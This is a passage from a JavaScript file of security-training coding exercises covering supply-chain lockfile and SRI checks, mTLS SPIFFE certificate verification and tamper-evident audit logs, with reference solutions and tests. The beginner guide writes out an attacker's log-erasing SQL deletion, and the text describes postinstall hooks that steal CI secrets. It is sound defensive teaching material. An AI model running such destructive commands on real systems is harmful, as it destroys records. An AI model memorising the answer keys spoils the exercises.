          whatInterviewerExpects: "Attackers publish higher-versioned public npm/PyPI packages matching internal company package names; strict scoped registry routing + exact pinned lockfile hashes (npm ci) + SRI verification reject unsigned or substituted binaries regardless of version number.",
          trapToAvoid: "Running npm install instead of npm ci in CI/CD pipelines (which silently upgrades ranges or alters lockfiles).",
          modelAnswer: "<p><strong>Dependency Confusion</strong> exploits misconfigured package resolvers by uploading a public package sharing a private internal name with a higher semver. Enterprise pipelines mitigate this with scoped private registries, exact pinned versions (no <code>^</code>/<code>~</code>), deterministic <code>npm ci</code> lockfile builds, and cryptographic SRI digest comparison before release.</p>"
        },
        {
          targetFirms: "Chainguard, GitHub, Cloudflare",
          question: "Why do security teams pass <code>--ignore-scripts</code> in CI/CD or restrict npm <code>postinstall</code> hooks?",
          whatInterviewerExpects: "Malicious npm packages execute arbitrary shell scripts immediately during <code>npm install</code> via <code>preinstall</code>/<code>postinstall</code> hooks to exfiltrate CI secrets (<code>AWS_ACCESS_KEY_ID</code>, <code>NPM_TOKEN</code>) even before tests ever run!",
          trapToAvoid: "Running unrestricted <code>npm install</code> inside CI runners loaded with production deploy secrets.",
          modelAnswer: "<p>npm lifecycle hooks (<code>preinstall</code>, <code>postinstall</code>) run arbitrary shell code automatically at install time—the primary vector used to steal CI environment tokens. Use <code>npm ci --ignore-scripts</code> (or allowlist explicit native builds), isolate CI credentials, and inspect lockfile diffs rigorously.</p>"
        },
        {
          targetFirms: "Stripe, Google",
          question: "What happens in a browser if you add an SRI <code>integrity=\"sha384-...\"</code> attribute to a third-party CDN <code>&lt;script&gt;</code> tag and forget <code>crossorigin=\"anonymous\"</code>?",
          whatInterviewerExpects: "Without CORS (<code>crossorigin=\"anonymous\"</code>), browsers treat cross-origin scripts as opaque and fail SRI verification (or refuse to inspect the body)! Both <code>integrity</code> and <code>crossorigin=\"anonymous\"</code> are mandatory.",
          trapToAvoid: "Adding <code>integrity=...</code> to cross-origin CDN assets without CORS headers and <code>crossorigin=\"anonymous\"</code>.",
          modelAnswer: "<p>Per the W3C SRI spec, cross-origin resources require CORS (<code>crossorigin=\"anonymous\"</code> on the tag plus <code>Access-Control-Allow-Origin</code> from the CDN) so the browser can hash the response bytes safely without leaking private cross-origin data.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifySupplyChainManifest(lockfile, deployedArtifacts)</code>.</p>
<ul>
  <li><code>lockfile</code>: dictionary <code>{ [pkgName]: { version: string, integrity: string } }</code></li>
  <li><code>deployedArtifacts</code>: array of <code>{ name: string, version: string, integrity: string }</code></li>
  <li>For each deployed artifact (plus detect unpinned versions inside deployed list):
    <ul>
      <li>Version must match exact pinned semver <code>/^\\d+\\.\\d+\\.\\d+$/</code> (reject <code>^</code>/<code>~</code>/<code>*</code> → push <code>'UNPINNED_VERSION:' + name</code>).</li>
      <li>Package must exist as own key in <code>lockfile</code> (else push <code>'UNDECLARED_DEPENDENCY:' + name</code>).</li>
      <li><code>art.version === lockfile[name].version</code> (else push <code>'VERSION_DRIFT:' + name</code>).</li>
      <li><code>art.integrity === lockfile[name].integrity</code> (else push <code>'SRI_HASH_MISMATCH:' + name</code>).</li>
    </ul>
  </li>
  <li>Return <code>{ verified: violations.length === 0, violations }</code>.</li>
</ul>`,
      functionName: 'verifySupplyChainManifest',
      starterCode: `/**
 * @param {Object} lockfile
 * @param {Array<{ name: string, version: string, integrity: string }>} deployedArtifacts
 */
function verifySupplyChainManifest(lockfile, deployedArtifacts) {
  // Implement SBOM lockfile pinning + SRI cryptographic verifier
}`,
      referenceSolution: `function verifySupplyChainManifest(lockfile, deployedArtifacts) {
  const violations = [];
  const exactSemver = /^\\d+\\.\\d+\\.\\d+$/;

  for (const art of deployedArtifacts || []) {
    if (!exactSemver.test(art.version || '')) {
      violations.push('UNPINNED_VERSION:' + art.name);
      continue;
    }
    if (!lockfile || !Object.prototype.hasOwnProperty.call(lockfile, art.name)) {
      violations.push('UNDECLARED_DEPENDENCY:' + art.name);
      continue;
    }
    const locked = lockfile[art.name];
    if (art.version !== locked.version) {
      violations.push('VERSION_DRIFT:' + art.name);
    } else if (art.integrity !== locked.integrity) {
      violations.push('SRI_HASH_MISMATCH:' + art.name);
    }
  }
  return { verified: violations.length === 0, violations };
}`,
      hints: [
        'Reject floating semvers like <code>^2.1.0</code> immediately before hash comparison.',
        'Compare BOTH locked version and exact cryptographic SRI integrity string.'
      ],
      tests: [
        {
          description: 'Approves exact-pinned dependencies matching lockfile SRI hashes',
          input: [
            { 'react': { version: '18.3.1', integrity: 'sha256-aaa' }, 'zod': { version: '3.23.8', integrity: 'sha256-bbb' } },
            [{ name: 'react', version: '18.3.1', integrity: 'sha256-aaa' }, { name: 'zod', version: '3.23.8', integrity: 'sha256-bbb' }]
          ],
          expected: { verified: true, violations: [] }
        },
        {
          description: 'Blocks compromised CDN script with SRI hash mismatch and floating caret version',
          input: [
            { 'polyfill': { version: '1.0.0', integrity: 'sha256-clean' } },
            [
              { name: 'polyfill', version: '1.0.0', integrity: 'sha256-TROJAN' },
              { name: 'lodash', version: '^4.17.21', integrity: 'sha256-x' }
            ]
          ],
          expected: { verified: false, violations: ['SRI_HASH_MISMATCH:polyfill', 'UNPINNED_VERSION:lodash'] }
        },
        {
          description: 'Flags undeclared dependency-confusion artifact missing from lockfile',
          input: [
            { 'react': { version: '18.3.1', integrity: 'sha256-aaa' } },
            [{ name: 'nexus-internal-utils', version: '99.0.0', integrity: 'sha256-evil' }]
          ],
          expected: { verified: false, violations: ['UNDECLARED_DEPENDENCY:nexus-internal-utils'] }
        }
      ]
    },
    {
      id: 'sec-47',
      title: 'mTLS X.509 Chain, Revocation & SPIFFE SAN Verifier',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Service-to-Service Identity Beyond Bearer Tokens (Zero-Trust Mesh / SPIFFE)</h4>
<p>In a Zero-Trust Kubernetes mesh (Istio/Envoy/SPIRE), trusting an IP address inside the VPC is obsolete. Every microservice presents an X.509 client certificate during <strong>Mutual TLS (mTLS)</strong> handshake:</p>
<ul>
  <li><strong>Chain Signature Integrity:</strong> Leaf → Intermediate(s) → Trusted Root CA anchor.</li>
  <li><strong>Validity Window + Revocation:</strong> Every certificate in the chain MUST fall within <code>[notBeforeSec, notAfterSec]</code> and NOT appear in revoked serial numbers (CRL/OCSP).</li>
  <li><strong>Extended Key Usage &amp; SAN (Subject Alternative Name):</strong> Leaf cert must permit <code>clientAuth</code> and carry the exact expected service SAN (e.g. <code>spiffe://nexustrade.io/svc/settlement</code>), rather than relying on deprecated Common Name (CN)!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Client Certificate Pinning & SAN Validation on Bank/Payment APIs',
        explanation: 'Financial/UPI/SEPA bank integrations require mTLS client certificates in Mendix Cloud Settings, ensuring mutually authenticated TLS transport bound to the service identity.'
      },
      interviewQuestion: {
        targetFirms: 'Cloudflare, Google (ALTS/BeyondCorp), HashiCorp, Stripe',
        question: 'Why does service-mesh mTLS verify Subject Alternative Name (SAN) SPIFFE URIs instead of trusting source VPC IPs or deprecated Common Names?',
        whatInterviewerExpects: 'Pod IPs churn continuously and lateral movement inside a VPC compromises IP trust. Cryptographic X.509 SANs (e.g. spiffe://cluster/ns/sa) cryptographically bind workload identity at TLS handshake, while enforcing chain expiry, revocation, and EKU clientAuth.',
        trapToAvoid: 'Checking leaf expiry only without checking intermediate CA expiration or EKU clientAuth.',
        modelAnswer: '<p>Zero-Trust assumes the internal network is hostile. Short-lived X.509 workload certificates bind identity to <strong>SPIFFE SAN URIs</strong> verified during mTLS handshake. Validators check the complete chain up to a trusted CA anchor, enforce expiry and revocation on every link, verify <code>clientAuth</code> EKU on the leaf, and match expected SAN identity.</p>'
      },
      beginnerGuide: [
        "<h4>Why Mutual TLS (mTLS) &amp; SPIFFE Identity Exist</h4>",
        "<p>In normal HTTPS (one-way TLS), your browser checks the bank's certificate—the bank doesn't ask your browser for an X.509 certificate. Inside a Zero-Trust microservice cluster, trusting an internal IP address like <code>10.0.4.12</code> is obsolete: Kubernetes pods constantly restart with recycled IPs, and an attacker with SSRF or one compromised pod could spoof internal calls!</p>",
        "<h4>How Mutual TLS (mTLS) + SPIFFE Solves Workload Identity</h4>",
        "<p>With <strong>mTLS</strong>, BOTH client and server present signed X.509 certificates during the TLS handshake! Each microservice holds an automatically rotated short-lived certificate containing a cryptographic <strong>SPIFFE SAN URI</strong> (like <code>spiffe://nexustrade.prod/ns/trading/sa/order-router</code>), proving exact workload identity regardless of IP address.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Verify complete chain structure &amp; root trust anchor:</strong> Walk leaf -&gt; intermediate -&gt; root, confirming issuer linkage and that the root belongs to <code>trustedRootIds</code>.</li>",
        "  <li><strong>Check validity windows &amp; revocation on EVERY link:</strong> Ensure <code>notBefore &lt;= nowSec &lt;= notAfter</code> AND no certificate serial appears in CRL/OCSP revocation lists.</li>",
        "  <li><strong>Verify Extended Key Usage (EKU):</strong> Leaf cert must authorize <code>clientAuth</code> (an email or server-only cert cannot impersonate a client workload!).</li>",
        "  <li><strong>Match exact SPIFFE SAN identity:</strong> Verify <code>expectedSan</code> exists in the leaf's Subject Alternative Names—never trust deprecated Common Names (CN) or source IPs!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "When Mendix integrates with OpenBanking, UPI, or SEPA payment rails, admins upload the Mendix client certificate + private key in Mendix Cloud Environment Settings and validate partner client certificates via Cloud WAF / custom headers or TLS termination proxies.",
        inFullStack: "Kubernetes service meshes (Istio/Envoy/Linkerd + SPIRE) issue short-lived X.509 SPIFFE certificates to every pod, performing automatic mTLS handshakes, OCSP/CRL revocation checks, and SAN-based authorization policies at L4/L7.",
        mentalBridge: "Standard TLS proves the server's identity to the caller; mTLS proves BOTH sides' cryptographic workload identities inside the TLS handshake so internal VPC IPs never need implicit trust."
      },
      realtimeExample: {
        title: "NexusTrade Node.js mTLS Settlement Peer Verifier",
        scenario: "When an internal service connects over mTLS to NexusTrade's Settlement Engine, the TLS socket extracts the verified peer certificate and asserts SPIFFE SAN identity and revocation state before passing the request.",
        code: [
          "export function assertMtlsSpiffePeer(req, allowedSpiffeIds, revokedSerials) {",
          "  if (!req.client?.authorized) {",
          "    throw new Error(`MTLS_HANDSHAKE_UNTRUSTED:${req.client?.authorizationError}`);",
          "  }",
          "  const cert = req.socket.getPeerCertificate(false);",
          "  if (!cert || revokedSerials.has(cert.serialNumber)) {",
          "    throw new Error('MTLS_CERT_MISSING_OR_REVOKED');",
          "  }",
          "  const sans = String(cert.subjectaltname || '')",
          "    .split(',')",
          "    .map((s) => s.trim().replace(/^URI:/, ''));",
          "  const matched = sans.find((san) => allowedSpiffeIds.includes(san));",
          "  if (!matched) throw new Error('MTLS_SPIFFE_SAN_DENIED');",
          "  return matched;",
          "}"
        ].join('\n'),
        walkthrough: "Even after Node's OpenSSL TLS layer validates signatures against the CA (<code>req.client.authorized</code>), the handler explicitly checks revocation serials and matches the cryptographically signed <code>URI:spiffe://...</code> Subject Alternative Name against an allowlist of authorized caller services."
      },
      interviewQuestions: [
        {
          targetFirms: "Cloudflare, Google (ALTS/BeyondCorp), HashiCorp, Stripe",
          question: "Why does service-mesh mTLS verify Subject Alternative Name (SAN) SPIFFE URIs instead of trusting source VPC IPs or deprecated Common Names?",
          whatInterviewerExpects: "Pod IPs churn continuously and lateral movement inside a VPC compromises IP trust. Cryptographic X.509 SANs (e.g. spiffe://cluster/ns/sa) cryptographically bind workload identity at TLS handshake, while enforcing chain expiry, revocation, and EKU clientAuth.",
          trapToAvoid: "Checking leaf expiry only without checking intermediate CA expiration or EKU clientAuth.",
          modelAnswer: "<p>Zero-Trust assumes the internal network is hostile. Short-lived X.509 workload certificates bind identity to <strong>SPIFFE SAN URIs</strong> verified during mTLS handshake. Validators check the complete chain up to a trusted CA anchor, enforce expiry and revocation on every link, verify <code>clientAuth</code> EKU on the leaf, and match expected SAN identity.</p>"
        },
        {
          targetFirms: "Cloudflare, Google (ALTS), HashiCorp",
          question: "Why did RFC 6125 / modern PKI deprecate matching host/service identity in the X.509 Common Name (CN) in favor of Subject Alternative Name (SAN)?",
          whatInterviewerExpects: "CN is a single unformatted human display string with ambiguous parsing rules across TLS stacks; SAN explicitly types entries (<code>DNS:</code>, <code>URI:</code>, <code>IP:</code>) and supports multiple structured identities cleanly without ambiguity.",
          trapToAvoid: "Writing peer verification code that reads <code>cert.subject.CN</code>.",
          modelAnswer: "<p>X.509 Common Name (CN) was designed as a free-form human label without strict typing (leading to wildcard/spoofing bugs), whereas <strong>Subject Alternative Name (SAN)</strong> enforces explicit typed entries (<code>URI:spiffe://...</code>, <code>DNS:...</code>, <code>IP:...</code>). Modern browsers and Zero-Trust meshes ignore CN completely during identity matching.</p>"
        },
        {
          targetFirms: "Stripe, Envoy/Istio",
          question: "Why do SPIFFE/SPIRE architectures rotate mTLS workload certificates every 1–24 hours instead of checking massive CRLs on every handshake?",
          whatInterviewerExpects: "Short-lived SVID certificates (e.g., 1h TTL) dramatically shrink compromised certificate windows and eliminate fragile external OCSP/CRL lookup latency/availability failures at scale.",
          trapToAvoid: "Issuing 5-year static internal service mTLS certificates.",
          modelAnswer: "<p>Traditional CRL/OCSP checks add handshake latency and fail awkwardly during network partitions. Issuing <strong>short-lived 1-hour SPIFFE SVID certificates</strong> rotated automatically by SPIRE means compromised keys expire rapidly on their own, keeping revocation lists tiny or emergency-only.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifyMtlsPeerIdentity(certChain, trustedRootIds, revokedSerials, expectedSan, nowSec)</code>.</p>
<ul>
  <li><code>certChain</code>: ordered <code>[leafCert, ...intermediates, rootAnchorCert]</code> where each cert has <code>{ serial, subjectId, issuerId, notBeforeSec, notAfterSec, signatureValid, keyUsage?: string[], sanList?: string[] }</code>.</li>
  <li>Enforce checks in order:
    <ol>
      <li>Chain must have <code>length &gt;= 1</code> (else <code>'EMPTY_CHAIN'</code>).</li>
      <li>For every cert: check <code>cert.signatureValid === true</code> (else <code>'INVALID_CERT_SIGNATURE'</code>), not in <code>revokedSerials</code> (else <code>'CERT_REVOKED'</code>), and <code>nowSec &gt;= cert.notBeforeSec &amp;&amp; nowSec &lt;= cert.notAfterSec</code> (else <code>'CERT_EXPIRED_OR_NOT_YET_VALID'</code>).</li>
      <li>Verify linkage: for each <code>i &lt; chain.length - 1</code>, <code>chain[i].issuerId === chain[i + 1].subjectId</code> (else <code>'BROKEN_CHAIN_LINK'</code>).</li>
      <li>Verify top cert's <code>issuerId</code> (for self-signed root, <code>root.subjectId</code>) is in <code>trustedRootIds</code> (else <code>'UNTRUSTED_ROOT_CA'</code>).</li>
      <li>On leaf (<code>certChain[0]</code>): require <code>(leaf.keyUsage || []).includes('clientAuth')</code> (else <code>'MISSING_CLIENT_AUTH_EKU'</code>) and <code>(leaf.sanList || []).includes(expectedSan)</code> (else <code>'SAN_IDENTITY_MISMATCH'</code>).</li>
    </ol>
  </li>
</ul>`,
      functionName: 'verifyMtlsPeerIdentity',
      starterCode: `/**
 * @param {Array<Object>} certChain
 * @param {string[]} trustedRootIds
 * @param {string[]} revokedSerials
 * @param {string} expectedSan
 * @param {number} nowSec
 */
function verifyMtlsPeerIdentity(certChain, trustedRootIds, revokedSerials, expectedSan, nowSec) {
  // Implement mTLS X.509 chain, revocation, EKU, and SPIFFE SAN verifier
}`,
      referenceSolution: `function verifyMtlsPeerIdentity(certChain, trustedRootIds, revokedSerials, expectedSan, nowSec) {
  if (!Array.isArray(certChain) || certChain.length === 0) {
    return { verified: false, reason: 'EMPTY_CHAIN', peerSan: null };
  }
  const revSet = new Set(revokedSerials || []);
  const rootSet = new Set(trustedRootIds || []);

  for (let i = 0; i < certChain.length; i++) {
    const c = certChain[i];
    if (!c.signatureValid) return { verified: false, reason: 'INVALID_CERT_SIGNATURE', peerSan: null };
    if (revSet.has(c.serial)) return { verified: false, reason: 'CERT_REVOKED', peerSan: null };
    if (nowSec < c.notBeforeSec || nowSec > c.notAfterSec) {
      return { verified: false, reason: 'CERT_EXPIRED_OR_NOT_YET_VALID', peerSan: null };
    }
    if (i < certChain.length - 1 && c.issuerId !== certChain[i + 1].subjectId) {
      return { verified: false, reason: 'BROKEN_CHAIN_LINK', peerSan: null };
    }
  }

  const top = certChain[certChain.length - 1];
  if (!rootSet.has(top.issuerId) && !rootSet.has(top.subjectId)) {
    return { verified: false, reason: 'UNTRUSTED_ROOT_CA', peerSan: null };
  }

  const leaf = certChain[0];
  if (!Array.isArray(leaf.keyUsage) || !leaf.keyUsage.includes('clientAuth')) {
    return { verified: false, reason: 'MISSING_CLIENT_AUTH_EKU', peerSan: null };
  }
  if (!Array.isArray(leaf.sanList) || !leaf.sanList.includes(expectedSan)) {
    return { verified: false, reason: 'SAN_IDENTITY_MISMATCH', peerSan: null };
  }
  return { verified: true, reason: 'OK', peerSan: expectedSan };
}`,
      hints: [
        'Validate expiry, signature, and revocation across EVERY certificate in the chain—an expired intermediate invalidates the leaf!',
        'Verify both <code>clientAuth</code> EKU and exact SAN match against <code>expectedSan</code>.'
      ],
      tests: [
        {
          description: 'Approves valid mTLS leaf -> root chain with SPIFFE SAN and clientAuth EKU',
          input: [
            [
              {
                serial: 'sn-leaf-1',
                subjectId: 'svc-orders',
                issuerId: 'ca-nexus-root',
                notBeforeSec: 1700000000,
                notAfterSec: 1700086400,
                signatureValid: true,
                keyUsage: ['digitalSignature', 'clientAuth'],
                sanList: ['spiffe://nexustrade.io/svc/orders']
              },
              {
                serial: 'sn-root-1',
                subjectId: 'ca-nexus-root',
                issuerId: 'ca-nexus-root',
                notBeforeSec: 1600000000,
                notAfterSec: 1900000000,
                signatureValid: true
              }
            ],
            ['ca-nexus-root'],
            [],
            'spiffe://nexustrade.io/svc/orders',
            1700001000
          ],
          expected: { verified: true, reason: 'OK', peerSan: 'spiffe://nexustrade.io/svc/orders' }
        },
        {
          description: 'Rejects compromised certificate serial listed in CRL/OCSP revocation set',
          input: [
            [
              {
                serial: 'sn-compromised',
                subjectId: 'svc-orders',
                issuerId: 'ca-nexus-root',
                notBeforeSec: 1700000000,
                notAfterSec: 1700086400,
                signatureValid: true,
                keyUsage: ['clientAuth'],
                sanList: ['spiffe://nexustrade.io/svc/orders']
              }
            ],
            ['ca-nexus-root'],
            ['sn-compromised'],
            'spiffe://nexustrade.io/svc/orders',
            1700001000
          ],
          expected: { verified: false, reason: 'CERT_REVOKED', peerSan: null }
        },
        {
          description: 'Rejects valid mTLS peer cert belonging to a different service SAN (lateral impersonation)',
          input: [
            [
              {
                serial: 'sn-metrics',
                subjectId: 'svc-metrics',
                issuerId: 'ca-nexus-root',
                notBeforeSec: 1700000000,
                notAfterSec: 1700086400,
                signatureValid: true,
                keyUsage: ['clientAuth'],
                sanList: ['spiffe://nexustrade.io/svc/metrics']
              }
            ],
            ['ca-nexus-root'],
            [],
            'spiffe://nexustrade.io/svc/settlement',
            1700001000
          ],
          expected: { verified: false, reason: 'SAN_IDENTITY_MISMATCH', peerSan: null }
        }
      ]
    },
    {
      id: 'sec-48',
      title: 'Tamper-Evident SHA-256 Hash-Chained Audit Log Verifier',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Cryptographic Immutability for Financial &amp; Compliance Audit Trails</h4>
<p>Plain database audit tables allow a compromised DBA with <code>UPDATE</code>/<code>DELETE</code> rights to erase malicious wire approvals silently. A <strong>Hash-Chained Audit Ledger</strong> binds every record <code>i</code> cryptographically to record <code>i - 1</code>:</p>
<pre><code>hash[i] = SHA256(prevHash + "|" + seq + "|" + timestamp + "|" + JSON.stringify(payload))</code></pre>
<p>Editing any historic field alters <code>hash[i]</code> and breaks every downstream <code>prevHash</code> link all the way to the externally notarized chain head—while sequential <code>seq</code> numbers catch silent record deletions!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Cryptographically Linked AuditTrail Ledger vs Plain Audit Entities',
        explanation: 'Pairing Mendix AuditTrail entities with an append-only SHA-256 hash chain lets external SOC2 auditors prove zero rows were altered or deleted post-facto.'
      },
      interviewQuestion: {
        targetFirms: 'Coinbase, AWS CloudTrail, Stripe, Robinhood',
        question: 'How does a SHA-256 hash chain detect retroactive log tampering OR middle-row deletion—and why must you anchor the chain head externally?',
        whatInterviewerExpects: 'Each record includes prevHash inside its SHA-256 input plus monotonic sequence numbers; tampering breaks the chain forward, deletion creates a seq/prevHash gap. Anchoring the head hash periodically in WORM/S3 Object Lock prevents an attacker from rewriting the entire chain from genesis.',
        trapToAvoid: 'Forgetting external head anchoring (letting an attacker recompute every hash from entry 1 onward cleanly).',
        modelAnswer: '<p>Binding <code>SHA256(prevHash | seq | timestamp | payload)</code> links every audit log sequentially so mutating or deleting a past entry breaks downstream verification immediately. Anchoring chain heads to external immutable WORM storage prevents an attacker with DB access from recomputing the entire chain forward unnoticed.</p>'
      },
      beginnerGuide: [
        "<h4>Why Tamper-Evident Hash-Chained Audit Logs Exist</h4>",
        "<p>Every fintech system records an audit log (\"Alice approved wire transfer #8812 at 14:02\"). But if those audit logs sit in a normal PostgreSQL table, a rogue DBA or attacker who compromises database credentials can run <code>DELETE FROM audit_logs WHERE id = 8812</code> or rewrite the amount—erasing their tracks cleanly!</p>",
        "<h4>How Cryptographic Hash Chaining Prevents Silent Editing</h4>",
        "<p>Inspired by Merkle chains (the same math behind Git commits and blockchains), each audit entry computes its own SHA-256 hash using <code>prevHash + seq + timestamp + payload</code>! Now, changing even 1 digit in entry #5 changes entry #5's hash, which immediately breaks entry #6, #7, #8... all the way to the end! Deleting a middle entry breaks the monotonic sequence number AND the <code>prevHash</code> link.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Start from a known Genesis Hash:</strong> Entry #1 links to 64 zeros (or a known checkpoint anchor).</li>",
        "  <li><strong>Check monotonic sequence numbers:</strong> Require <code>entry.seq === prevSeq + 1</code> so middle-row deletion or reordering is caught immediately.</li>",
        "  <li><strong>Check chain continuity:</strong> Require <code>entry.prevHash === expectedPrevHash</code>.</li>",
        "  <li><strong>Recompute &amp; verify entry hash in constant time:</strong> Recompute <code>SHA256(prevHash + \"|\" + seq + \"|\" + timestamp + \"|\" + payload)</code> and compare to <code>entry.hash</code>; anchor the latest head hash externally (e.g., S3 Object Lock WORM) so even a DBA cannot rewrite the entire chain from scratch!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "The standard Mendix AuditTrail module stores change logs inside regular database tables modifiable by a DBA. Upgrading financial compliance logs to append a SHA-256 hash chain linking each <code>AuditEntry</code> to its predecessor (plus exporting periodic head anchors to immutable S3 Object Lock) satisfies tamper-evidence audits.",
        inFullStack: "Full-stack Node.js + PostgreSQL audit ledgers serialize writes sequentially (or per-tenant partition chain) inside an append-only table (revoking <code>UPDATE</code>/<code>DELETE</code> grants from the app role) and ship hourly chain-head digests to WORM storage.",
        mentalBridge: "A plain audit table is a pencil ledger; a SHA-256 hash chain is a numbered wax-sealed chain where erasing or altering any past page snaps every link after it."
      },
      realtimeExample: {
        title: "NexusTrade Append-Only Tamper-Evident Audit Writer",
        scenario: "Whenever an admin grants break-glass access or approves a settlement on NexusTrade, the audit service appends a hash-chained row inside a serialized DB transaction and periodically anchors the head digest to AWS S3 Object Lock.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export async function appendChainedAudit(db, eventPayload) {",
          "  return db.tx(async (t) => {",
          "    // Advisory/row lock serializes chain head progression cleanly",
          "    const head = await t.oneOrNone(",
          "      'SELECT seq, entry_hash FROM audit_ledger ORDER BY seq DESC LIMIT 1 FOR UPDATE'",
          "    );",
          "    const prevHash = head ? head.entry_hash : '0'.repeat(64);",
          "    const seq = head ? head.seq + 1 : 1;",
          "    const ts = new Date().toISOString();",
          "    const canonical = `${prevHash}|${seq}|${ts}|${JSON.stringify(eventPayload)}`;",
          "    const entryHash = crypto.createHash('sha256').update(canonical).digest('hex');",
          "",
          "    await t.none(",
          "      'INSERT INTO audit_ledger (seq, prev_hash, created_at, payload, entry_hash) VALUES ($1,$2,$3,$4,$5)',",
          "      [seq, prevHash, ts, eventPayload, entryHash]",
          "    );",
          "    return { seq, entryHash };",
          "  });",
          "}"
        ].join('\n'),
        walkthrough: "Serializing reads of the latest row with <code>FOR UPDATE</code> prevents concurrent audit writers from forking the chain with duplicate <code>seq</code> numbers, while deterministic canonical serialization ensures independent auditors can re-verify every hash later."
      },
      interviewQuestions: [
        {
          targetFirms: "Coinbase, AWS CloudTrail, Stripe, Robinhood",
          question: "How does a SHA-256 hash chain detect retroactive log tampering OR middle-row deletion—and why must you anchor the chain head externally?",
          whatInterviewerExpects: "Each record includes prevHash inside its SHA-256 input plus monotonic sequence numbers; tampering breaks the chain forward, deletion creates a seq/prevHash gap. Anchoring the head hash periodically in WORM/S3 Object Lock prevents an attacker from rewriting the entire chain from genesis.",
          trapToAvoid: "Forgetting external head anchoring (letting an attacker recompute every hash from entry 1 onward cleanly).",
          modelAnswer: "<p>Binding <code>SHA256(prevHash | seq | timestamp | payload)</code> links every audit log sequentially so mutating or deleting a past entry breaks downstream verification immediately. Anchoring chain heads to external immutable WORM storage prevents an attacker with DB access from recomputing the entire chain forward unnoticed.</p>"
        },
        {
          targetFirms: "Coinbase, AWS CloudTrail, Stripe",
          question: "If an attacker gains full root access to the audit PostgreSQL database, why doesn't a SHA-256 hash chain alone stop them from forging history—and how do you close that gap?",
          whatInterviewerExpects: "With full DB write access, the attacker can alter row #5 AND recompute every hash from #5 to #1000 so the internal DB chain still looks self-consistent! You MUST periodically anchor head hashes to an external immutable WORM store (AWS S3 Object Lock, QLDB, or signed external syslog) outside DB admin reach.",
          trapToAvoid: "Claiming a database-only hash chain is unforgeable against a compromised DBA.",
          modelAnswer: "<p>A purely local hash chain detects accidental corruption or naive single-row edits, yet a compromised DBA could edit row #5 and recalculate rows #6..N cleanly. Anchoring periodic head digests (or signed Merkle roots) out-of-band into WORM storage (S3 Object Lock / separate SIEM account) makes retroactive chain rewrites immediately detectable.</p>"
        },
        {
          targetFirms: "Robinhood, Datadog",
          question: "How do you scale hash-chained audit logging to 10,000 events/sec without creating a single global PostgreSQL row lock bottleneck?",
          whatInterviewerExpects: "Partition independent hash chains per <code>tenantId</code> or shard key (e.g., 64 shards), or batch events into fast cryptographic Merkle trees every 1 second so throughput scales horizontally while preserving strict tamper evidence.",
          trapToAvoid: "Forcing every microservice worldwide to serialize behind one single global database lock.",
          modelAnswer: "<p>A single global chain serializes all writes on one lock. Scale cleanly by maintaining independent hash chains partitioned by <code>tenant_id</code> (or fixed shard buckets), or buffer high-rate events into 1-second Merkle tree batches whose Merkle roots are hash-chained sequentially.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifyAuditLogChain(entries, genesisHash)</code> using provided <code>_sha256Hex</code>.</p>
<ul>
  <li><code>entries</code>: ordered array of <code>{ seq, timestamp, payload, prevHash, hash }</code></li>
  <li>Starting from <code>expectedPrevHash = genesisHash</code> and <code>expectedSeq = 1</code>:
    <ul>
      <li>Check <code>entry.seq === expectedSeq</code> (else break with <code>{ valid: false, brokenAtSeq: entry.seq, reason: 'SEQUENCE_GAP' }</code>).</li>
      <li>Check <code>entry.prevHash === expectedPrevHash</code> (else <code>'BROKEN_PREV_HASH'</code>).</li>
      <li>Compute <code>computed = _sha256Hex(expectedPrevHash + '|' + entry.seq + '|' + entry.timestamp + '|' + JSON.stringify(entry.payload))</code>; if <code>computed !== entry.hash</code> → return <code>{ valid: false, brokenAtSeq: entry.seq, reason: 'HASH_TAMPERED' }</code>.</li>
      <li>Advance <code>expectedPrevHash = entry.hash</code> and <code>expectedSeq++</code>.</li>
    </ul>
  </li>
  <li>If all entries pass, return <code>{ valid: true, brokenAtSeq: null, reason: 'CHAIN_INTACT', headHash: expectedPrevHash }</code>.</li>
</ul>`,
      functionName: 'verifyAuditLogChain',
      starterCode: `function _sha256Hex(message) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = [];
  for (let i = 0; i < message.length; i++) {
    let cp = message.codePointAt(i); if (cp > 0xffff) i++;
    if (cp <= 0x7f) bytes.push(cp);
    else if (cp <= 0x7ff) bytes.push(0xc0|(cp>>6),0x80|(cp&0x3f));
